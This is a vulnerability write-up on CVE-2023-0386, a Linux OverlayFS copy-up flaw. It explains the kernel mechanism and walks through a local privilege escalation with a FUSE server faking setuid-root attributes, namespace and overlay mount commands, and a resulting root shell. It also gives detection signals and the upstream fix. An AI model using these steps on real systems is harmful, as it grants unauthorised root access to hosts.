# overlayfs copy-up UID race (CVE-2023-0386)

> Unprivileged user copies a root-owned setuid binary from a FUSE lower layer into an OverlayFS upper directory; the kernel preserves the setuid bit and root ownership because it never checks that the file's UID/GID are mapped in the caller's user namespace.

## Mechanism

!!! note "Why it works"
    OverlayFS implements *copy-up*: when a file that lives on a read-only
    `lowerdir` is modified through the merged mount, the kernel copies it into
    the writable `upperdir` before applying the change. The copy is supposed to
    faithfully reproduce the source file's attributes — ownership, mode bits
    (including setuid), and extended attributes.

    The bug lives in `fs/overlayfs/copy_up.c`. `ovl_copy_up_one()` reads the
    source inode's `stat` (including `uid`, `gid`, and the setuid mode bits) and
    re-creates the file in the upper layer with those exact attributes. The
    invariant it *should* enforce, but does not, is that the copied UID/GID must
    be representable in the current user namespace. Without that check, an
    unprivileged user who controls the lower filesystem can present a file that
    claims `uid=0`, mode `04755` (setuid-root), and have the kernel honour those
    attributes when it writes the file into a directory the user can execute
    from.

    The natural way to control the lower filesystem is **FUSE**: an unprivileged
    user can mount a FUSE filesystem whose `getattr` handler returns whatever it
    likes, including `st_uid = 0` and `st_mode = S_ISUID | 0755`. The
    `upperdir`/`workdir` are placed on a real writable filesystem (e.g. `/tmp`).
    When copy-up fires, the kernel takes the FUSE-supplied attributes at face
    value and produces a genuine root-owned setuid binary on disk. Executing it
    runs the attacker's code as root.

    Unlike the Ubuntu-only GameOver(lay) CVEs, CVE-2023-0386 is a **mainline**
    bug: it affects upstream kernels roughly 5.11 through 6.1.x (fixed by
    `4f11ada10d0a`). It still typically requires unprivileged user namespaces so
    that the unprivileged caller can perform the `mount` of FUSE and OverlayFS.

## Walkthrough

The classic public PoC (e.g. xkaneiki / Werqy3) splits into two cooperating
processes: a FUSE server that exports a fake setuid-root binary, and a client
that mounts OverlayFS over it and triggers copy-up.

1. Confirm the kernel is in range and unprivileged userns + FUSE are available:

```console
$ uname -r
5.19.0-32-generic
$ cat /proc/sys/kernel/unprivileged_userns_clone   # Debian/Ubuntu knob
1
$ ls -l /dev/fuse
crw-rw-rw- 1 root root 10, 229 ... /dev/fuse
```

2. The FUSE server exports a single file whose `getattr` reports it as a
   root-owned, setuid binary. Conceptually its handler returns:

```c
static int gece_getattr(const char *path, struct stat *st, ...)
{
    st->st_uid  = 0;                       /* claim root ownership */
    st->st_gid  = 0;
    st->st_mode = S_IFREG | S_ISUID | 0777;/* setuid bit set      */
    st->st_size = magic_payload_size;
    return 0;
}
```

3. In a new user + mount namespace, mount OverlayFS with the FUSE export as the
   `lowerdir` and a writable directory as `upperdir`:

```console
$ unshare -rm   # CLONE_NEWUSER | CLONE_NEWNS, maps current uid->0 inside ns
# mount -t overlay overlay \
      -o lowerdir=/fuse_mnt,upperdir=/tmp/upper,workdir=/tmp/work \
      /tmp/merged
```

4. Trigger copy-up by touching/modifying the magic file through the merged
   mount. The kernel copies the FUSE file into `/tmp/upper`, preserving the
   bogus `uid=0` and the setuid bit:

```console
# touch /tmp/merged/magic_file
# ls -l /tmp/upper/magic_file
-rwsr-xr-x 1 root root ... /tmp/upper/magic_file
```

5. Outside the namespace, `/tmp/upper/magic_file` is now a real setuid-root
   binary on the host filesystem. Executing it gives a root shell:

```console
$ /tmp/upper/magic_file
# id
uid=0(root) gid=0(root) groups=0(root),...
```

The binary's payload simply does `setuid(0); setgid(0); execl("/bin/bash", ...)`
which succeeds because the kernel applied the setuid bit on `exec`.

## Detection

- Watch for **setuid binaries appearing in world-writable directories**
  (`/tmp`, `/var/tmp`, `/dev/shm`) — copy-up upper dirs are usually there.
- Audit `execve` of a root-owned setuid file immediately followed by
  `setuid(0)` from a process whose real uid is non-zero.
- Flag unprivileged processes that mount both `fuse`/`fuse.*` and `overlay`
  filesystems in quick succession inside a user namespace.

## Mitigation

- Apply the fix commit `4f11ada10d0ad3fd53e2bd67806351de63a4f9c3`, which adds a
  mapping check in copy-up:

```c
if (!kuid_has_mapping(current_user_ns(), ctx.stat.uid) ||
    !kgid_has_mapping(current_user_ns(), ctx.stat.gid))
    return -EOVERFLOW;
```

- Disable unprivileged user namespaces (`kernel.unprivileged_userns_clone=0`)
  or restrict FUSE for unprivileged users where containers do not need them.
- For containers, deny `mount` and the FUSE device via seccomp/AppArmor.

## References

- [The OverlayFS vulnerability CVE-2023-0386: Overview, detection, and remediation — Datadog Security Labs](https://securitylabs.datadoghq.com/articles/overlayfs-cve-2023-0386/)
- [CVE-2023-0386: Linux kernel OverlayFS Privilege Escalation — Armis](https://www.armis.com/threat-alert/linux-kernel-overlayfs-privilege-escalation-vulnerability/)
- [CVE-2023-0386: A Linux kernel bug in overlayfs — vsociety](https://vsociety.medium.com/cve-2023-0386-a-linux-kernel-bug-in-overlayfs-4dc60520fc36)
